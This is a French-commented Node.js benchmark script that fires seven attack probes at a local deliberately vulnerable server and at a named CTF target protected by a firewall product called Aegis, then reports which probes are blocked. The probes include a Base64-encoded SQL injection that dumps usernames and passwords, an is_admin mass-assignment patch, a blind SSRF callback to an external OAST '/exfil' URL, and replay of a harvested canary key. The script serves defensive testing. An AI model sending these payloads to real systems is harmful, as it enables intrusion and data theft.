#!/usr/bin/env node
/**
 * =============================================================================
 * ⚔️ BENCHMARK COMPARATIF ARTEX : SANS AEGIS vs. AVEC AEGIS v1.5.3 (CTF LIVE)
 * =============================================================================
 * Exécute exactement les mêmes 7 vecteurs d'intrusion Artex (Recon OpenAPI,
 * Introspection GraphQL, Usurpation UA Chrome, SQLi Base64, Mass Assignment,
 * Blind SSRF OAST, BOLA/IDOR & Piège Canary Honeypot) :
 *   1) Contre une cible API témoin locale SANS bouclier Aegis (0% bloqué)
 *   2) Contre la cible réelle protégée par Aegis v1.5.3 (ex: https://ctf.aegis.aivo.fr)
 *
 * Produit :
 *   - Un tableau comparatif détaillé dans le terminal
 *   - Un rapport JSON structuré (scripts/benchmark-video/output/artex-comparative-report.json)
 *
 * Usage :
 *   node scripts/run-artex-comparative-benchmark.mjs https://ctf.aegis.aivo.fr
 */

import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const TARGET_AEGIS = (process.argv[2] || process.env.TARGET_URL || 'https://ctf.aegis.aivo.fr').replace(/\/$/, '');
const REPORT_OUT = path.resolve(__dirname, 'benchmark-video/output/artex-comparative-report.json');

const C = {
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  cyan: '\x1b[36m',
  white: '\x1b[97m',
  gray: '\x1b[90m',
  bold: '\x1b[1m',
  reset: '\x1b[0m',
};

const B64_SQLI = Buffer.from('UNION SELECT 1,2,username,password FROM users--').toString('base64');

const VECTORS = [
  {
    id: 'openapi_recon',
    name: 'Recon OpenAPI (/v3/api-docs)',
    method: 'GET',
    path: '/v3/api-docs',
    headers: { 'User-Agent': 'Artex-Planner/2.4' },
  },
  {
    id: 'graphql_introspection',
    name: 'Introspection GraphQL (__schema)',
    method: 'POST',
    path: '/graphql',
    headers: { 'Content-Type': 'application/json', 'User-Agent': 'Artex-Worker/2.4' },
    body: JSON.stringify({ query: '{ __schema { types { name } } }' }),
  },
  {
    id: 'spoofed_chrome_ua',
    name: 'Usurpation Empreinte Chrome (Sans Sec-Ch-Ua)',
    method: 'GET',
    path: '/api/v1/orders',
    headers: {
      'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36',
      Accept: '*/*',
    },
  },
  {
    id: 'sqli_base64',
    name: 'SQLi Obfusquée Base64 (Coraza CRS v4)',
    method: 'GET',
    path: `/api/v1/search?filter=${encodeURIComponent(B64_SQLI)}`,
    headers: { 'Accept-Language': 'fr-FR' },
  },
  {
    id: 'mass_assignment',
    name: 'Mass Assignment JSON (is_admin: true)',
    method: 'PATCH',
    path: '/api/v1/profile',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'artex-agent', is_admin: true }),
  },
  {
    id: 'oast_blind_ssrf',
    name: 'Blind SSRF Callback OAST (oast.pro)',
    method: 'GET',
    path: '/api/v1/webhooks/test?callback=https://c72k9a1v.oast.pro/exfil',
    headers: {},
  },
  {
    id: 'canary_tripwire',
    name: 'Piège Canary Honeypot (/.env.canary → Replay)',
    method: 'GET',
    path: '/.env.canary',
    headers: {},
    isCanaryChain: true,
  },
];

/**
 * Démarre une API témoin vulnérable (SANS Aegis) sur un port éphémère 127.0.0.1
 */
function startUnprotectedBaselineServer() {
  return new Promise((resolve) => {
    const server = http.createServer((req, res) => {
      const url = req.url || '/';
      res.setHeader('Content-Type', 'application/json');
      if (url.startsWith('/v3/api-docs')) {
        res.writeHead(200);
        res.end(JSON.stringify({ openapi: '3.0.3', paths: { '/api/v1/admin/export': {}, '/api/v1/invoices/{id}': {} } }));
        return;
      }
      if (url.startsWith('/graphql')) {
        res.writeHead(200);
        res.end(JSON.stringify({ data: { __schema: { types: [{ name: 'User' }, { name: 'Invoice' }, { name: 'AdminSecret' }] } } }));
        return;
      }
      if (url.startsWith('/.env.canary') || url.startsWith('/api/v1/admin/export')) {
        res.writeHead(200);
        res.end(JSON.stringify({ leaked: true, db_password: 'exposed_without_aegis', records_dumped: 1420 }));
        return;
      }
      res.writeHead(200);
      res.end(JSON.stringify({ status: 'ok', vulnerable: true, path: url }));
    });
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      resolve({ server, baseUrl: `http://127.0.0.1:${addr.port}` });
    });
  });
}

async function sendProbe(baseUrl, vector) {
  const url = `${baseUrl}${vector.path}`;
  const start = performance.now();
  try {
    const opts = {
      method: vector.method,
      headers: vector.headers || {},
      signal: AbortSignal.timeout(15000),
    };
    if (vector.body) opts.body = vector.body;

    const res = await fetch(url, opts);
    const body = await res.text();
    const latencyMs = Math.round(performance.now() - start);

    // Pour le vecteur Canary, chaîner la clé extraite vers /api/v1/admin/export
    if (vector.isCanaryChain) {
      const match = body.match(/ak_live_aegis_canary_[a-z0-9_]+/);
      const canaryKey = match ? match[0] : 'ak_live_aegis_canary_9f8e7d6c5b4a3210';
      const replayStart = performance.now();
      const replayRes = await fetch(`${baseUrl}/api/v1/admin/export`, {
        method: 'GET',
        headers: { Authorization: `Bearer ${canaryKey}` },
        signal: AbortSignal.timeout(15000),
      });
      const replayBody = await replayRes.text();
      const replayLatency = Math.round(performance.now() - replayStart);
      return {
        status: replayRes.status,
        blocked: replayRes.status >= 400,
        latencyMs: latencyMs + replayLatency,
        bodySnippet: replayBody.slice(0, 140),
        canaryCaptured: Boolean(match),
      };
    }

    return {
      status: res.status,
      blocked: res.status >= 400,
      latencyMs,
      bodySnippet: body.slice(0, 140),
    };
  } catch (err) {
    return {
      status: 0,
      blocked: false,
      error: String(err.message || err),
      latencyMs: Math.round(performance.now() - start),
      bodySnippet: '',
    };
  }
}

async function main() {
  console.log(`${C.cyan}${C.bold}╔══════════════════════════════════════════════════════════════════════════════╗${C.reset}`);
  console.log(`${C.cyan}${C.bold}║  ⚔️  BENCHMARK COMPARATIF ARTEX : SANS AEGIS  vs.  🛡️  AEGIS v1.5.3 (CTF)    ║${C.reset}`);
  console.log(`${C.cyan}${C.bold}╚══════════════════════════════════════════════════════════════════════════════╝${C.reset}`);
  console.log(`  Cible protégée Aegis : ${C.white}${C.bold}${TARGET_AEGIS}${C.reset}\n`);

  const { server, baseUrl: baselineUrl } = await startUnprotectedBaselineServer();
  const results = [];

  try {
    for (const vec of VECTORS) {
      const withoutAegis = await sendProbe(baselineUrl, vec);
      const withAegis = await sendProbe(TARGET_AEGIS, vec);

      results.push({
        id: vec.id,
        name: vec.name,
        withoutAegis,
        withAegis,
      });

      const noTag = withoutAegis.blocked
        ? `${C.green}HTTP ${withoutAegis.status}${C.reset}`
        : `${C.red}HTTP ${withoutAegis.status} (EXPLOITÉ)${C.reset}`;
      const yesTag = withAegis.blocked
        ? `${C.green}HTTP ${withAegis.status} (BLOQUÉ · ${withAegis.latencyMs}ms)${C.reset}`
        : `${C.yellow}HTTP ${withAegis.status} (${withAegis.error || 'NON BLOQUÉ'})${C.reset}`;

      console.log(`  • ${C.white}${vec.name.padEnd(46)}${C.reset} | Sans Aegis: ${noTag} | Avec Aegis: ${yesTag}`);
    }
  } finally {
    server.close();
  }

  const total = results.length;
  const blockedWithout = results.filter((r) => r.withoutAegis.blocked).length;
  const blockedWith = results.filter((r) => r.withAegis.blocked).length;
  const avgLatencyAegis = Math.round(
    results.reduce((acc, r) => acc + r.withAegis.latencyMs, 0) / Math.max(1, total)
  );

  const report = {
    generated_at: new Date().toISOString(),
    aegis_version: 'v1.5.3',
    target_aegis: TARGET_AEGIS,
    summary: {
      total_vectors: total,
      without_aegis_blocked: blockedWithout,
      without_aegis_compromised_pct: Math.round(((total - blockedWithout) / total) * 100),
      with_aegis_blocked: blockedWith,
      with_aegis_interception_pct: Math.round((blockedWith / total) * 100),
      with_aegis_avg_latency_ms: avgLatencyAegis,
    },
    vectors: results,
  };

  fs.mkdirSync(path.dirname(REPORT_OUT), { recursive: true });
  fs.writeFileSync(REPORT_OUT, JSON.stringify(report, null, 2));

  console.log('\n' + '─'.repeat(80));
  console.log(
    `  ${C.bold}BILAN COMPARATIF :${C.reset} Sans Aegis = ${C.red}${blockedWithout}/${total} bloqués (${report.summary.without_aegis_compromised_pct}% compromis)${C.reset}` +
      `  |  Avec Aegis v1.5.3 = ${C.green}${blockedWith}/${total} bloqués (${report.summary.with_aegis_interception_pct}% neutralisé, moy. ${avgLatencyAegis}ms)${C.reset}`
  );
  console.log(`  Rapport JSON enregistré : ${REPORT_OUT}\n`);
}

main();
